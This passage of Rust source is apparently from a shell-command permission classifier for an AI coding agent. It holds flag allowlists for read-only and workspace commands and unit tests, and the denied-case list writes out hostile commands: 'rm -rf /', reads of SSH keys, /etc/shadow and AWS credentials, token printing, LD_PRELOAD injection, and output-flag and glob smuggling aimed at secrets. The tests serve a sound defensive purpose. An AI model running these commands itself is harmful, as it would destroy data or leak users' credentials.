                long_val: &["--block-size", "--type", "--exclude-type"],
                long_eq_val: &["--output"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| all_safe_paths(&p.operands)),
        "du" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "abchHkLmsSx",
                short_val: "Bd",
                long_bool: &[
                    "--all",
                    "--apparent-size",
                    "--bytes",
                    "--total",
                    "--human-readable",
                    "--si",
                    "--summarize",
                    "--separate-dirs",
                    "--one-file-system",
                    "--dereference",
                    "--version",
                    "--help",
                ],
                long_val: &["--block-size", "--max-depth", "--exclude"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| all_safe_paths(&p.operands)),
        "free" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "bkmgtphltwV",
                long_bool: &[
                    "--bytes",
                    "--kibi",
                    "--mebi",
                    "--gibi",
                    "--tebi",
                    "--kilo",
                    "--mega",
                    "--giga",
                    "--tera",
                    "--human",
                    "--si",
                    "--lohi",
                    "--total",
                    "--wide",
                    "--version",
                    "--help",
                ],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| p.operands.is_empty()),
        "ps" => is_read_only_ps(args),
        "grep" => is_read_only_grep(args),
        "rg" => is_read_only_rg(args),
        "imp" => is_read_only_imp(args),
        "git" => is_read_only_git(args),
        "gcloud" => is_read_only_gcloud(args),
        "aws" => is_read_only_aws(args),
        "az" => is_read_only_az(args),
        "gh" => is_read_only_gh(args),
        "cargo" => args.len() == 1 && matches!(args[0].as_str(), "--version" | "-V" | "version"),
        "rustc" | "python3" => args.len() == 1 && matches!(args[0].as_str(), "--version" | "-V"),
        "node" => args.len() == 1 && matches!(args[0].as_str(), "--version" | "-v"),
        "tailscale" => is_read_only_tailscale(args),
        _ => false,
    }
}

fn is_read_only_date(args: &[String]) -> bool {
    let Some(p) = parse_allowed_flags(
        args,
        &FlagSpec {
            short_bool: "uRI",
            short_val: "dr",
            long_bool: &[
                "--utc",
                "--universal",
                "--rfc-email",
                "--iso-8601",
                "--version",
                "--help",
            ],
            long_val: &["--date", "--reference", "--rfc-3339"],
            long_eq_val: &["--iso-8601"],
            ..FlagSpec::default()
        },
    ) else {
        return false;
    };
    if p.values_for_short('r')
        .chain(p.values_for_long("--reference"))
        .any(is_sensitive_path)
    {
        return false;
    }
    // Only `+FORMAT` operands are allowed; bare operands set the system clock.
    p.operands.len() <= 1 && p.operands.iter().all(|o| o.starts_with('+'))
}

fn is_read_only_ps(args: &[String]) -> bool {
    if args.iter().any(|a| a.to_ascii_lowercase().contains("environ")) {
        return false;
    }
    let Some(p) = parse_allowed_flags(
        args,
        &FlagSpec {
            short_bool: "aAefFljHTwV",
            short_val: "pPuUgGCo",
            long_bool: &["--no-headers", "--forest", "--version", "--help"],
            long_val: &["--pid", "--ppid", "--user", "--sort", "--format"],
            ..FlagSpec::default()
        },
    ) else {
        return false;
    };
    // Allow common BSD-style flag clusters (e.g. `ps aux`, `ps ax`) while explicitly excluding
    // `e` (which prints process environment variables).
    p.operands.len() <= 1
        && p.operands
            .iter()
            .all(|o| !o.is_empty() && o.chars().all(|c| "auxwfjlh".contains(c)))
}

fn is_read_only_grep(args: &[String]) -> bool {
    let Some(p) = parse_allowed_flags(
        args,
        &FlagSpec {
            short_bool: "EFGivwxclLnhHoqrRsIa",
            short_val: "emABC",
            long_bool: &[
                "--extended-regexp",
                "--fixed-strings",
                "--basic-regexp",
                "--ignore-case",
                "--invert-match",
                "--word-regexp",
                "--line-regexp",
                "--count",
                "--files-with-matches",
                "--files-without-match",
                "--line-number",
                "--no-filename",
                "--with-filename",
                "--only-matching",
                "--quiet",
                "--silent",
                "--recursive",
                "--dereference-recursive",
                "--no-messages",
                "--line-buffered",
                "--color",
                "--version",
                "--help",
            ],
            long_val: &[
                "--regexp",
                "--max-count",
                "--after-context",
                "--before-context",
                "--context",
                "--include",
                "--exclude",
                "--exclude-dir",
            ],
            long_eq_val: &["--color"],
            ..FlagSpec::default()
        },
    ) else {
        return false;
    };
    if p.has_version_or_help() {
        return p.operands.is_empty();
    }
    if !p.values_for_long("--include").all(|g| is_safe_include_glob(g, false)) {
        return false;
    }
    let has_e = p.has_short('e') || p.has_long("--regexp");
    let recursive = p.has_short('r')
        || p.has_short('R')
        || p.has_long("--recursive")
        || p.has_long("--dereference-recursive");
    let path_ops = if has_e {
        &p.operands[..]
    } else if p.operands.is_empty() {
        return false;
    } else {
        &p.operands[1..]
    };
    // Require an explicit path (or recursive mode) so `grep` never hangs reading stdin.
    (!path_ops.is_empty() || recursive) && all_safe_readable_paths(path_ops)
}

fn is_read_only_rg(args: &[String]) -> bool {
    let Some(p) = parse_allowed_flags(
        args,
        &FlagSpec {
            short_bool: "iFsSvwxclLnhHoqIN",
            short_val: "emABCgtTdM",
            long_bool: &[
                "--ignore-case",
                "--fixed-strings",
                "--case-sensitive",
                "--smart-case",
                "--invert-match",
                "--word-regexp",
                "--line-regexp",
                "--count",
                "--count-matches",
                "--files",
                "--files-with-matches",
                "--files-without-match",
                "--line-number",
                "--no-line-number",
                "--no-filename",
                "--with-filename",
                "--only-matching",
                "--quiet",
                "--no-heading",
                "--heading",
                "--column",
                "--vimgrep",
                "--json",
                "--stats",
                "--multiline",
                "--sort-files",
                "--version",
                "--help",
            ],
            long_val: &[
                "--regexp",
                "--max-count",
                "--after-context",
                "--before-context",
                "--context",
                "--glob",
                "--iglob",
                "--type",
                "--type-not",
                "--max-depth",
                "--max-columns",
                "--color",
                "--sort",
                "--sortr",
            ],
            ..FlagSpec::default()
        },
    ) else {
        return false;
    };
    if p.has_version_or_help() {
        return p.operands.is_empty();
    }
    if !p
        .values_for_short('g')
        .chain(p.values_for_long("--glob"))
        .chain(p.values_for_long("--iglob"))
        .all(|g| is_safe_include_glob(g, true))
    {
        return false;
    }
    let files_mode = p.has_long("--files");
    let has_e = p.has_short('e') || p.has_long("--regexp");
    let path_ops = if files_mode || has_e {
        &p.operands[..]
    } else if p.operands.is_empty() {
        return false;
    } else {
        &p.operands[1..]
    };
    all_safe_readable_paths(path_ops)
}

fn is_read_only_imp(args: &[String]) -> bool {
    let Some(sub) = args.first().map(String::as_str) else {
        return false;
    };
    let rest = &args[1..];
    match sub {
        "--version" | "-V" | "version" => rest.is_empty(),
        "status" | "doctor" => parse_allowed_flags(
            rest,
            &FlagSpec {
                short_bool: "qv",
                long_bool: &["--json", "--quiet", "--verbose", "--strict", "--help"],
                long_eq_val: &["--format"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| p.operands.is_empty()),
        _ => false,
    }
}

fn is_read_only_git(args: &[String]) -> bool {
    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "--no-pager" | "--no-optional-locks" => i += 1,
            "-C" => {
                let Some(dir) = args.get(i + 1) else {
                    return false;
                };
                if is_sensitive_path(dir) {
                    return false;
                }
                i += 2;
            }
            _ => break,
        }
    }
    let Some(sub) = args.get(i).map(String::as_str) else {
        return false;
    };
    let rest = &args[i + 1..];
    match sub {
        "--version" | "version" => rest.is_empty(),
        "status" => parse_allowed_flags(
            rest,
            &FlagSpec {
                short_bool: "sbv",
                short_opt_val: "u",
                long_bool: &[
                    "--short",
                    "--branch",
                    "--porcelain",
                    "--long",
                    "--verbose",
                    "--ignored",
                    "--untracked-files",
                    "--find-renames",
                    "--no-renames",
                    "--no-ahead-behind",
                    "--ahead-behind",
                    "--show-stash",
                ],
                long_eq_val: &["--porcelain", "--untracked-files", "--ignored", "--find-renames"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| all_safe_git_operands(&p.operands)),
        "diff" => parse_allowed_flags(
            rest,
            &FlagSpec {
                short_bool: "wbuR",
                short_opt_val: "U",
                long_bool: &[
                    "--cached",
                    "--staged",
                    "--stat",
                    "--numstat",
                    "--shortstat",
                    "--summary",
                    "--name-only",
                    "--name-status",
                    "--color",
                    "--no-color",
                    "--no-ext-diff",
                    "--no-textconv",
                    "--no-renames",
                    "--check",
                    "--ignore-all-space",
                    "--ignore-space-change",
                    "--word-diff",
                    "--quiet",
                ],
                long_val: &["--diff-filter"],
                long_eq_val: &["--unified", "--color", "--word-diff", "--stat"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| all_safe_git_operands(&p.operands)),
        "log" => parse_allowed_flags(
            rest,
            &FlagSpec {
                short_bool: "p",
                short_val: "n",
                short_opt_val: "U",
                long_bool: &[
                    "--oneline",
                    "--stat",
                    "--numstat",
                    "--shortstat",
                    "--name-only",
                    "--name-status",
                    "--graph",
                    "--decorate",
                    "--no-decorate",
                    "--no-merges",
                    "--merges",
                    "--first-parent",
                    "--reverse",
                    "--all",
                    "--color",
                    "--no-color",
                    "--pretty",
                    "--no-ext-diff",
                    "--no-textconv",
                    "--abbrev-commit",
                    "--follow",
                ],
                long_val: &[
                    "--max-count",
                    "--skip",
                    "--since",
                    "--after",
                    "--until",
                    "--before",
                    "--author",
                    "--grep",
                    "--date",
                ],
                long_eq_val: &["--format", "--pretty", "--decorate", "--color", "--unified"],
            },
        )
        .is_some_and(|p| all_safe_git_operands(&p.operands)),
        "show" => parse_allowed_flags(
            rest,
            &FlagSpec {
                short_bool: "sp",
                short_opt_val: "U",
                long_bool: &[
                    "--stat",
                    "--numstat",
                    "--shortstat",
                    "--name-only",
                    "--name-status",
                    "--no-patch",
                    "--oneline",
                    "--color",
                    "--no-color",
                    "--pretty",
                    "--no-ext-diff",
                    "--no-textconv",
                    "--abbrev-commit",
                    "--quiet",
                ],
                long_val: &["--date"],
                long_eq_val: &["--format", "--pretty", "--color", "--unified"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| all_safe_git_operands(&p.operands)),
        "branch" => parse_allowed_flags(
            rest,
            &FlagSpec {
                short_bool: "larv",
                long_bool: &[
                    "--list",
                    "--all",
                    "--remotes",
                    "--verbose",
                    "--show-current",
                    "--color",
                    "--no-color",
                    "--merged",
                    "--no-merged",
                ],
                long_val: &["--format", "--sort"],
                long_eq_val: &["--color", "--merged", "--no-merged"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            let has_list = p.has_long("--list") || p.has_short('l');
            let has_current = p.has_long("--show-current");
            if has_current {
                p.operands.is_empty()
            } else {
                has_list
            }
        }),
        "rev-parse" => parse_allowed_flags(
            rest,
            &FlagSpec {
                short_bool: "q",
                long_bool: &[
                    "--show-toplevel",
                    "--show-cdup",
                    "--show-prefix",
                    "--abbrev-ref",
                    "--short",
                    "--verify",
                    "--quiet",
                    "--git-dir",
                    "--git-common-dir",
                    "--is-inside-work-tree",
                    "--is-inside-git-dir",
                    "--is-bare-repository",
                    "--is-shallow-repository",
                    "--symbolic",
                    "--symbolic-full-name",
                ],
                long_eq_val: &["--short", "--abbrev-ref"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| !rest.is_empty() && all_safe_git_operands(&p.operands)),
        _ => false,
    }
}

fn is_read_only_gcloud(args: &[String]) -> bool {
    let Some(first) = args.first().map(String::as_str) else {
        return false;
    };
    if matches!(first, "--version" | "-v" | "version") {
        return args.len() == 1;
    }
    let Some(second) = args.get(1).map(String::as_str) else {
        return false;
    };
    if !matches!(
        (first, second),
        ("config", "list") | ("auth", "list") | ("projects", "list")
    ) {
        return false;
    }
    let rest = &args[2..];
    let Some(p) = parse_allowed_flags(
        rest,
        &FlagSpec {
            short_bool: "q",
            long_bool: &["--quiet", "--all", "--no-user-output-enabled", "--uri", "--help"],
            long_val: &[
                "--format",
                "--filter",
                "--limit",
                "--project",
                "--sort-by",
                "--verbosity",
                "--page-size",
                "--configuration",
                "--filter-account",
            ],
            ..FlagSpec::default()
        },
    ) else {
        return false;
    };
    if (first, second) == ("config", "list") {
        // Optional single `section/property` filter such as `project` or `compute/region`.
        p.operands.len() <= 1
            && p.operands
                .iter()
                .all(|o| !o.is_empty() && o.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'/' || b == b'-'))
    } else {
        p.operands.is_empty()
    }
}

fn is_read_only_aws(args: &[String]) -> bool {
    if args.len() == 1 && args[0] == "--version" {
        return true;
    }
    if args.len() < 2 || args[0] != "sts" || args[1] != "get-caller-identity" {
        return false;
    }
    parse_allowed_flags(
        &args[2..],
        &FlagSpec {
            long_bool: &["--no-cli-pager", "--no-paginate", "--no-cli-auto-prompt"],
            long_val: &["--output", "--profile", "--region", "--query"],
            ..FlagSpec::default()
        },
    )
    .is_some_and(|p| {
        p.operands.is_empty()
            && p.long_values.iter().all(|(_, v)| {
                let lower = v.to_ascii_lowercase();
                !lower.starts_with("file://") && !lower.starts_with("fileb://")
            })
    })
}

fn is_read_only_az(args: &[String]) -> bool {
    if args.len() == 1 && matches!(args[0].as_str(), "--version" | "version") {
        return true;
    }
    if args.len() < 2 || args[0] != "account" || args[1] != "show" {
        return false;
    }
    parse_allowed_flags(
        &args[2..],
        &FlagSpec {
            short_val: "ons",
            long_bool: &["--only-show-errors", "--help"],
            long_val: &["--output", "--query", "--subscription", "--name"],
            ..FlagSpec::default()
        },
    )
    .is_some_and(|p| p.operands.is_empty())
}

fn is_read_only_gh(args: &[String]) -> bool {
    if args.len() == 1 && matches!(args[0].as_str(), "--version" | "version") {
        return true;
    }
    if args.len() < 2 || args[0] != "auth" || args[1] != "status" {
        return false;
    }
    // Explicitly omits `-t` / `--show-token` and `--jq` (gojq exposes the `env` builtin) to
    // prevent dumping credentials or environment variables into prompts.
    parse_allowed_flags(
        &args[2..],
        &FlagSpec {
            short_bool: "a",
            short_val: "h",
            long_bool: &["--active", "--help"],
            long_val: &["--hostname", "--json"],
            ..FlagSpec::default()
        },
    )
    .is_some_and(|p| p.operands.is_empty())
}

fn is_read_only_tailscale(args: &[String]) -> bool {
    let Some(sub) = args.first().map(String::as_str) else {
        return false;
    };
    let rest = &args[1..];
    match sub {
        "version" | "--version" => parse_allowed_flags(
            rest,
            &FlagSpec {
                long_bool: &["--json", "--daemon"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| p.operands.is_empty()),
        "status" => parse_allowed_flags(
            rest,
            &FlagSpec {
                long_bool: &["--json", "--peers", "--self", "--active", "--header"],
                long_eq_val: &["--peers", "--self"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| p.operands.is_empty()),
        _ => false,
    }
}

fn normalize_abs_path(path: &Path) -> Option<PathBuf> {
    if !path.is_absolute() {
        return None;
    }
    let mut out = PathBuf::new();
    for comp in path.components() {
        match comp {
            Component::Prefix(p) => out.push(p.as_os_str()),
            Component::RootDir => out.push(comp.as_os_str()),
            Component::CurDir => {}
            Component::ParentDir => {
                if !out.pop() {
                    return None;
                }
            }
            Component::Normal(seg) => out.push(seg),
        }
    }
    Some(out)
}

fn resolve_within_workspace(raw: &Path, base_cwd: &Path, ws_root: &Path) -> Option<PathBuf> {
    let raw_str = raw.to_str()?;
    if raw_str.is_empty() || raw_str.starts_with('~') || is_sensitive_path(raw_str) {
        return None;
    }
    let joined = if raw.is_absolute() {
        raw.to_path_buf()
    } else {
        base_cwd.join(raw)
    };
    let norm = normalize_abs_path(&joined)?;
    let norm_str = norm.to_str()?;
    if is_sensitive_path(norm_str) {
        return None;
    }
    norm.starts_with(ws_root).then_some(norm)
}

fn all_within_workspace(operands: &[&str], base_cwd: &Path, ws_root: &Path) -> bool {
    operands
        .iter()
        .all(|op| resolve_within_workspace(Path::new(op), base_cwd, ws_root).is_some())
}

fn is_workspace_non_destructive_argv(argv: &[String], base_cwd: &Path, ws_root: &Path) -> bool {
    let Some(exe) = argv.first().and_then(|a| resolve_executable_name(a)) else {
        return false;
    };
    let args = &argv[1..];
    match exe {
        "mkdir" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "pv",
                long_bool: &["--parents", "--verbose"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            !p.operands.is_empty() && all_within_workspace(&p.operands, base_cwd, ws_root)
        }),
        "touch" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "acm",
                long_bool: &["--no-create"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            !p.operands.is_empty() && all_within_workspace(&p.operands, base_cwd, ws_root)
        }),
        "cp" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "nrRvp",
                long_bool: &["--no-clobber", "--recursive", "--verbose"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            p.operands.len() >= 2 && all_within_workspace(&p.operands, base_cwd, ws_root)
        }),
        "git" => match args.first().map(String::as_str) {
            Some("add") => parse_allowed_flags(
                &args[1..],
                &FlagSpec {
                    short_bool: "nvu",
                    long_bool: &["--dry-run", "--verbose", "--update", "--intent-to-add"],
                    ..FlagSpec::default()
                },
            )
            .is_some_and(|p| {
                !p.operands.is_empty() && all_within_workspace(&p.operands, base_cwd, ws_root)
            }),
            _ => false,
        },
        "cargo" => {
            let Some(sub) = args.first().map(String::as_str) else {
                return false;
            };
            if !matches!(sub, "check" | "build" | "test" | "clippy" | "fmt") {
                return false;
            }
            let rest = &args[1..];
            let (before_dd, after_dd) = match rest.iter().position(|a| a == "--") {
                Some(idx) => (&rest[..idx], &rest[idx + 1..]),
                None => (rest, &[][..]),
            };
            let Some(p) = parse_allowed_flags(
                before_dd,
                &FlagSpec {
                    short_bool: "qv",
                    short_val: "pjF",
                    long_bool: &[
                        "--workspace",
                        "--all-targets",
                        "--all-features",
                        "--no-default-features",
                        "--lib",
                        "--bins",
                        "--tests",
                        "--release",
                        "--locked",
                        "--frozen",
                        "--offline",
                        "--no-run",
                        "--no-fail-fast",
                        "--check",
                        "--quiet",
                        "--verbose",
                        "--all",
                    ],
                    long_val: &[
                        "--package",
                        "--bin",
                        "--test",
                        "--features",
                        "--jobs",
                        "--manifest-path",
                        "--target-dir",
                        "--message-format",
                        "--color",
                    ],
                    ..FlagSpec::default()
                },
            ) else {
                return false;
            };
            // Cargo accepts optional values (`num_args(0..=1)`) on flags like `--bin`/`--test`/
            // `--package`; reject `-`-prefixed values so disallowed flags (e.g. `--config=...`)
            // cannot be smuggled as a preceding flag's value.
            if p.short_values
                .iter()
                .map(|(_, v)| *v)
                .chain(p.long_values.iter().map(|(_, v)| *v))
                .any(|v| v.starts_with('-'))
            {
                return false;
            }
            if !p
                .values_for_long("--manifest-path")
                .chain(p.values_for_long("--target-dir"))
                .all(|v| resolve_within_workspace(Path::new(v), base_cwd, ws_root).is_some())
            {
                return false;
            }
            if !p
                .operands
                .iter()
                .all(|o| !o.starts_with('/') && !o.starts_with('~') && !o.contains(".."))
            {
                return false;
            }
            after_dd.iter().all(|a| {
                !a.starts_with('/')
                    && !a.starts_with('~')
                    && !a.contains("..")
                    && !a.contains("=/")
                    && !a.contains("=~")
            })
        }
        "rustfmt" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "q",
                long_bool: &["--check", "--quiet"],
                long_val: &["--edition"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            !p.operands.is_empty() && all_within_workspace(&p.operands, base_cwd, ws_root)
        }),
        "tsc" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_val: "p",
                long_bool: &["--noEmit", "--pretty", "--strict"],
                long_val: &["--project"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            p.values_for_short('p')
                .chain(p.values_for_long("--project"))
                .all(|v| resolve_within_workspace(Path::new(v), base_cwd, ws_root).is_some())
                && all_within_workspace(&p.operands, base_cwd, ws_root)
        }),
        "go" => {
            let Some(sub) = args.first().map(String::as_str) else {
                return false;
            };
            if !matches!(sub, "test" | "build" | "vet") {
                return false;
            }
            let Some(p) = parse_allowed_flags(
                &args[1..],
                &FlagSpec {
                    short_bool: "v",
                    ..FlagSpec::default()
                },
            ) else {
                return false;
            };
            p.operands.iter().all(|op| {
                if *op == "./..." {
                    return true;
                }
                let trimmed = op.strip_suffix("/...").unwrap_or(op);
                trimmed.starts_with("./")
                    && resolve_within_workspace(Path::new(trimmed), base_cwd, ws_root).is_some()
            })
        }
        "npm" | "pnpm" | "yarn" => {
            matches!(
                args.iter().map(String::as_str).collect::<Vec<_>>().as_slice(),
                ["test"] | ["run", "test" | "build" | "lint" | "typecheck"]
            )
        }
        "pytest" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "qvx",
                short_val: "k",
                long_bool: &["--quiet", "--verbose", "--no-header"],
                long_val: &["--maxfail", "--tb"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            p.operands.iter().all(|op| {
                let path_part = op.split("::").next().unwrap_or(op);
                resolve_within_workspace(Path::new(path_part), base_cwd, ws_root).is_some()
            })
        }),
        _ => false,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn policy_defaults_and_serde_fail_closed() {
        assert_eq!(
            AgentPermissionPolicy::default(),
            AgentPermissionPolicy::AutoAllowReadOnly
        );
        for (variant, wire) in [
            (
                AgentPermissionPolicy::AutoAllowReadOnly,
                "auto_allow_read_only",
            ),
            (AgentPermissionPolicy::AlwaysAsk, "always_ask"),
            (
                AgentPermissionPolicy::AutoAllowInWorkspace,
                "auto_allow_in_workspace",
            ),
        ] {
            assert_eq!(variant.as_str(), wire);
            let encoded = serde_json::to_value(variant).unwrap();
            assert_eq!(encoded, json!(wire));
            let decoded: AgentPermissionPolicy = serde_json::from_value(encoded).unwrap();
            assert_eq!(decoded, variant);
        }
        assert!(serde_json::from_value::<AgentPermissionPolicy>(json!("allow_all")).is_err());
        assert!(serde_json::from_value::<AgentPermissionPolicy>(json!("")).is_err());
        assert!(serde_json::from_value::<AgentPermissionPolicy>(json!(true)).is_err());
    }

    #[test]
    fn read_only_classifier_positive_cases() {
        let allowed = [
            "which imp gcloud",
            "which -a git",
            "command -v imp",
            "command -V gcloud",
            "type -a python3",
            "pwd",
            "pwd -P",
            "uname -a",
            "whoami",
            "id -un",
            "hostname",
            "hostname -f",
            "date",
            "date -u +%Y-%m-%dT%H:%M:%SZ",
            "ls",
            "ls -la src",
            "/bin/ls -la",
            "/usr/bin/which gcloud",
            "stat Cargo.toml",
            "file -b README.md",
            "head -n 20 README.md",
            "tail -n 50 src/lib.rs",
            "cat README.md",
            "wc -l src/lib.rs",
            "readlink -f /usr/bin/python3",
            "realpath src/lib.rs",
            "df -h",
            "du -sh src",
            "free -h",
            "uptime -p",
            "ps aux",
            "ps -ef",
            "ps -o pid,comm",
            "grep -rn TODO src",
            "rg -n \"fn main\" -g '*.rs' src",
            "rg --files src",
            "imp --version",
            "imp version",
            "imp status --json",
            "imp doctor",
            "git status",
            "git status --short --branch",
            "git --no-pager -C repo diff --stat",
            "git log -n 5 --oneline",
            "git branch --list -a",
            "git branch --show-current",
            "git rev-parse --show-toplevel",
            "git show --stat HEAD",
            "gcloud config list",
            "gcloud config list project --format=json",
            "gcloud auth list",
            "gcloud --version",
            "gcloud version",
            "gcloud projects list --limit=10",
            "aws --version",
            "aws sts get-caller-identity --output json",
            "az --version",
            "az account show -o json",
            "gh --version",
            "gh auth status",
            "cargo --version",
            "rustc --version",
            "node --version",
            "python3 --version",
            "tailscale status --json",
            "tailscale version",
            "which imp gcloud && gcloud config list",
            "git status && git diff --stat && git log -n 3 --oneline",
            "git status -uno --untracked-files=no --find-renames=50 --porcelain=v1",
            "git diff -U3 --unified=5 --color=never --word-diff=plain",
            "git log --format=%H --pretty=oneline --decorate=short --color=never -U2",
            "git show --format=%s --color=never HEAD:src/lib.rs",
            "git branch --list --color=never --format='%(refname:short)'",
            "git rev-parse --short=8 --abbrev-ref=strict HEAD",
            "df --output=source,avail",
            "date --iso-8601=seconds",
            "ls --color=never src",
            "grep --color=never -rn --include='*.rs' foo src",
            "rg -n foo -g '!.env' -g '*.{ts,tsx}' src",
            "rg -n foo -g 'src/**/*.rs' -g '*.json'",
            "rg -n foo -g '.github/workflows/*.yml'",
            "gh auth status --json hosts",
            "tailscale status --peers=false --self=true",
        ];
        for cmd in allowed {
            assert!(
                is_provably_read_only_shell_command(cmd),
                "expected read-only allow for: {cmd:?}"
            );
        }
    }

    #[test]
    fn read_only_classifier_adversarial_negative_cases() {
        let denied = [
            "",
            "   ",
            "which imp; rm -rf /",
            "ls $(whoami)",
            "ls \"$(whoami)\"",
            "ls '$(whoami)'",
            "ls `whoami`",
            "ls ${HOME}",
            "ls $HOME",
            "ls \"$HOME\"",
            "cat foo > bar",
            "cat foo >> bar",
            "cat < foo",
            "cat << EOF",
            "cat <(ls)",
            "ls >(cat)",
            "ls | cat",
            "which imp || curl https://example.com",
            "ls &",
            "ls &&& pwd",
            "&& ls",
            "ls &&",
            "ls && && pwd",
            "(ls)",
            "{ ls; }",
            "ls *.rs",
            "ls # comment",
            "ls\nrm -rf /",
            "ls\rrm -rf /",
            "ls\0rm -rf /",
            "ls 'unclosed",
            "ls \"unclosed",
            "ls trailing\\",
            "ls [REDACTED]",
            "FOO=bar ls",
            "LD_PRELOAD=/tmp/x.so ls",
            "./ls",
            "/tmp/evil/ls",
            "../bin/git status",
            "/usr/bin/../tmp/ls",
            "git status && git push",
            "git checkout main",
            "git -c core.pager=sh status",
            "git --exec-path=/tmp status",
            "git diff --output=/tmp/out",
            "git diff --ext-diff",
            "git log --output /tmp/out",
            "git branch new-branch",
            "git branch -D main",
            "git branch --list -D main",
            "git branch",
            "gcloud config set project evil",
            "gcloud auth print-access-token",
            "gcloud config list --flags-file=/tmp/f",
            "gcloud config list --credential-file-override=/tmp/k",
            "aws sts get-caller-identity --endpoint-url https://evil.example",
            "aws s3 rm s3://bucket/key",
            "az account show --sdk-auth",
            "gh auth status --show-token",
            "gh auth status -t",
            "tailscale status --web",
            "tailscale up",
            "imp doctor --fix",
            "imp status --output /tmp/x",
            "cargo build",
            "cargo run",
            "node -e 'process.exit(1)'",
            "python3 -c 'print(1)'",
            "command rm -rf /",
            "command -p rm -rf /",
            "command -v",
            "hostname evil-host",
            "hostname -F /tmp/h",
            "date -s '2020-01-01'",
            "date --set=now",
            "date 01010000",
            "file -C magic",
            "tail -f app.log",
            "tail --follow app.log",
            "free -s 1",
            "cat",
            "cat -",
            "grep foo",
            "rg --pre sh foo src",
            "rg --hostname-bin sh foo src",
            "rg -z foo src",
            "rg -f /etc/passwd src",
            "ps auxe",
            "ps -o pid,environ",
            "env",
            "printenv",
            "lsof",
            "find . -exec rm {} +",
            "sed -i 's/a/b/' foo",
            "rm -rf /",
            "mv a b",
            "chmod 644 foo",
            "curl https://example.com",
            "ssh user@host",
            "sudo ls",
            "bash -c 'ls'",
            "cat .env",
            "cat .env.production",
            "cat ~/.ssh/id_rsa",
            "head -n 5 /etc/shadow",
            "cat /proc/self/environ",
            "cat ~/.aws/credentials",
            "cat ~/.config/gh/hosts.yml",
            "cat server.key",
            "cat cert.pem",
            "rg secret .env",
            // Optional/`=`-only flag smuggling & naive flag-value scans (P0-1).
            "git diff --color --output=/tmp/pwn",
            "git diff --unified --output=/tmp/pwn",
            "git diff -U --output=/tmp/pwn",
            "git diff --color --no-index --color .env /dev/null",
            "git log --color --output=/tmp/pwn -p",
            "git log --pretty --output=/tmp/pwn -p",
            "git log --unified --output=/tmp/pwn",
            "git log -U --output=/tmp/pwn -p",
            "git log --format --output=/tmp/pwn -p",
            "git show --color --output=/tmp/pwn",
            "git show --pretty --output=/tmp/pwn",
            "git show --unified --output=/tmp/pwn",
            "git show -U --output=/tmp/pwn",
            "git show --format --output=/tmp/pwn",
            "git branch --format --list evil",
            "git branch --format --list --color -D victim2",
            "git branch --list --color -D victim2",
            "git branch --list --merged -D victim2",
            "git branch --show-current evil",
            "git status --untracked-files -z",
            "git status -u -z",
            "git status --find-renames -z",
            "git status --find-renames .env",
            "df --output --sync",
            "date --iso-8601 --set=now",
            "ls --color --hyperlink=always",
            "grep --color --file=.env src",
            "grep --exclude -r foo",
            "grep --exclude -e foo",
            "grep --exclude --help",
            "rg --glob --files",
            "rg --glob --help",
            "head -n --help",
            "stat -c --help",
            "tailscale status --peers false",
            "tailscale status --self --web",
            // `gh --jq` env builtin & `aws` file:// parameter loading (P1-1).
            "gh auth status --json hosts --jq env",
            "gh auth status --json hosts --jq 'env.SECRET'",
            "aws sts get-caller-identity --query file:///etc/shadow",
            // `..` traversal, `rg`/`grep` include globs, `rev:path`, & blocking devices (P1-2).
            "cat /etc/foo/../shadow",
            "cat ~/.aws/foo/../credentials",
            "cat /tmp/../proc/self/environ",
            "cat ../proc/self/environ",
            "cat /../../proc/1/mem",
            "cat ~/.ssh/../public.txt",
            "rg -g '.env' TOPSECRET",
            "rg --glob '**/.env' TOPSECRET",
            "rg --iglob '.ENV' TOPSECRET",
            "rg -g '.env*' TOPSECRET",
            "rg -g '.*' TOPSECRET",
            "rg -g '*' TOPSECRET",
            "rg -g '?env' TOPSECRET",
            "rg -g '*env' TOPSECRET",
            "rg -g '.[e]nv' TOPSECRET",
            "rg -g '.[]e]nv' TOPSECRET",
            "rg -g '*.pem' TOPSECRET",
            "rg -g '*.{rs,key}' TOPSECRET",
            "rg -g '.aws/cred*' TOPSECRET",
            "rg -g '.config/gh/*.yml' TOPSECRET",
            "rg -g '.\\env' TOPSECRET",
            "grep -r --include='.env' TOPSECRET .",
            "grep -r --include='*.pem' TOPSECRET .",
            "git show HEAD:.env",
            "git show :.env",
            "git show :0:.env",
            "git show HEAD:sub/../.env",
            "git show HEAD:.aws/foo/../credentials",
            "git diff HEAD:.env main:.env",
            "date -r /etc/shadow",
            "cat /dev/stdin",
            "cat /dev/zero",
            "head -n 1 /dev/urandom",
            "tail -n 1 /tmp/../dev/zero",
            "wc -c /proc/self/fd/0",
            "grep foo /dev/stdin",
            "pwd && pwd && pwd && pwd && pwd && pwd && pwd && pwd && pwd",
        ];
        for cmd in denied {
            assert!(
                !is_provably_read_only_shell_command(cmd),
